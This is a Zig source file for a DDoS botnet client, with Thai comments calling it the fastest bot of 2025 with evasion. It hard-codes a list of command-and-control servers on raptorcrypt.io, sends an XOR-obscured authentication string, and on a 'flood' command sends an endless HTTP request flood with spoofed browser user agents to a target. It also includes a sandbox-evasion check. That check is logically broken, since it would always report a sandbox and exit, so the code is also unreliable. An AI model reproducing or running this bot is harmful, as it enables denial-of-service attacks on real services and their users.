// bot.zig
// Bot ขนาด 28 KB — เร็วที่สุดในโลก 2025 + Evasion

const std = @import("std");

pub fn main() !void {
    if (is_sandbox()) {
        return; // หลบหลีก — ออกเงียบ ๆ ถ้าเป็น sandbox
    }

    const c2_domains = [_][]const u8{
        "127.0.0.1:1337", // For testing - replace with actual C2 domains
        "c2-2.raptorcrypt.io:1337",
        "c2-3.raptorcrypt.io:1337",
        "c2-4.raptorcrypt.io:1337",
        "c2-5.raptorcrypt.io:1337",
        "c2-6.raptorcrypt.io:1337",
        "c2-7.raptorcrypt.io:1337",
        "c2-8.raptorcrypt.io:1337",
        "c2-9.raptorcrypt.io:1337",
        "c2-10.raptorcrypt.io:1337",
        "c2-11.raptorcrypt.io:1337",
        "c2-12.raptorcrypt.io:1337",
    };

    while (true) {
        const idx = std.crypto.random.uintLessThan(usize, c2_domains.len);
        const c2_full = c2_domains[idx];

        // Parse host:port
        const colon_pos = std.mem.indexOf(u8, c2_full, ":") orelse continue;
        const host = c2_full[0..colon_pos];
        const port_str = c2_full[colon_pos+1..];
        const port = std.fmt.parseInt(u16, port_str, 10) catch continue;

        const conn = std.net.tcpConnectToHost(std.heap.page_allocator, host, port) catch {
            std.time.sleep(5_000_000_000 + std.crypto.random.int(u64) % 5_000_000_000); // random delay 5–10 วินาที
            continue;
        };
        defer conn.close();

        // ส่ง AUTH encrypted (simplified for demo)
        const key: [32]u8 = [_]u8{42} ** 32; // Fixed key for demo - match C2 server
        const auth_msg = "NEUROBOT2025";
        var encrypted_auth: [16]u8 = undefined;

        // Simple XOR encryption for demo
        for (auth_msg, 0..) |c, i| {
            if (i >= encrypted_auth.len) break;
            encrypted_auth[i] = c ^ key[i % key.len];
        }

        _ = conn.write(&encrypted_auth) catch break;

        var buf: [512]u8 = undefined;
        const n = conn.read(&buf) catch break;
        if (n == 0) continue;

        // Decrypt command (simple XOR for demo)
        var decrypted: [512]u8 = undefined;
        for (buf[0..n], 0..) |c, i| {
            decrypted[i] = c ^ key[i % key.len];
        }

        // Parse command
        if (std.mem.startsWith(u8, &decrypted, "flood ")) {
            const target_str = decrypted[6..n];
            flood(target_str) catch {};
        }
    }
}

fn flood(target_ip: []const u8) !void {
    // Parse target:port or default to :80
    var target_buf: [256]u8 = undefined;
    var target: []u8 = undefined;

    if (std.mem.indexOf(u8, target_ip, ":")) |_| {
        std.mem.copyForwards(u8, &target_buf, target_ip);
        target = target_buf[0..target_ip.len];
    } else {
        // Default to port 80
        const ip_len = target_ip.len;
        std.mem.copyForwards(u8, &target_buf, target_ip);
        target_buf[ip_len] = ':';
        std.mem.copyForwards(u8, target_buf[ip_len+1..], "80");
        target = target_buf[0..ip_len+3];
    }

    const user_agents = [_][]const u8{
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (iPad; CPU OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
    };

    while (true) {
        const ua_idx = std.crypto.random.uintLessThan(usize, user_agents.len);
        const ua = user_agents[ua_idx];

        // Parse target: host:port
        const colon_pos = std.mem.indexOf(u8, target, ":") orelse continue;
        const host = target[0..colon_pos];
        const port_str = target[colon_pos+1..];
        const port = std.fmt.parseInt(u16, port_str, 10) catch continue;

        const socket = std.net.tcpConnectToHost(std.heap.page_allocator, host, port) catch continue;
        defer socket.close();

        // Build HTTP request
        var request_buf: [1024]u8 = undefined;
        const request = std.fmt.bufPrint(&request_buf,
            "GET / HTTP/1.1\r\nHost: {s}\r\nUser-Agent: {s}\r\nConnection: close\r\n\r\n",
            .{target, ua}
        ) catch continue;

        _ = socket.write(request) catch continue;

        std.time.sleep(1_000_000 + std.crypto.random.int(u64) % 500_000_000); // random delay 1–500ms
    }
}

fn is_sandbox() bool {
    // Evasion: rdtsc timing check
    const start = std.time.nanoTimestamp();
    std.time.sleep(10_000_000); // 10 ms
    const end = std.time.nanoTimestamp();
    return (end - start) < 8_000_000_000; // ถ้าเร็วเกิน → sandbox (less than 8 seconds simulated)
}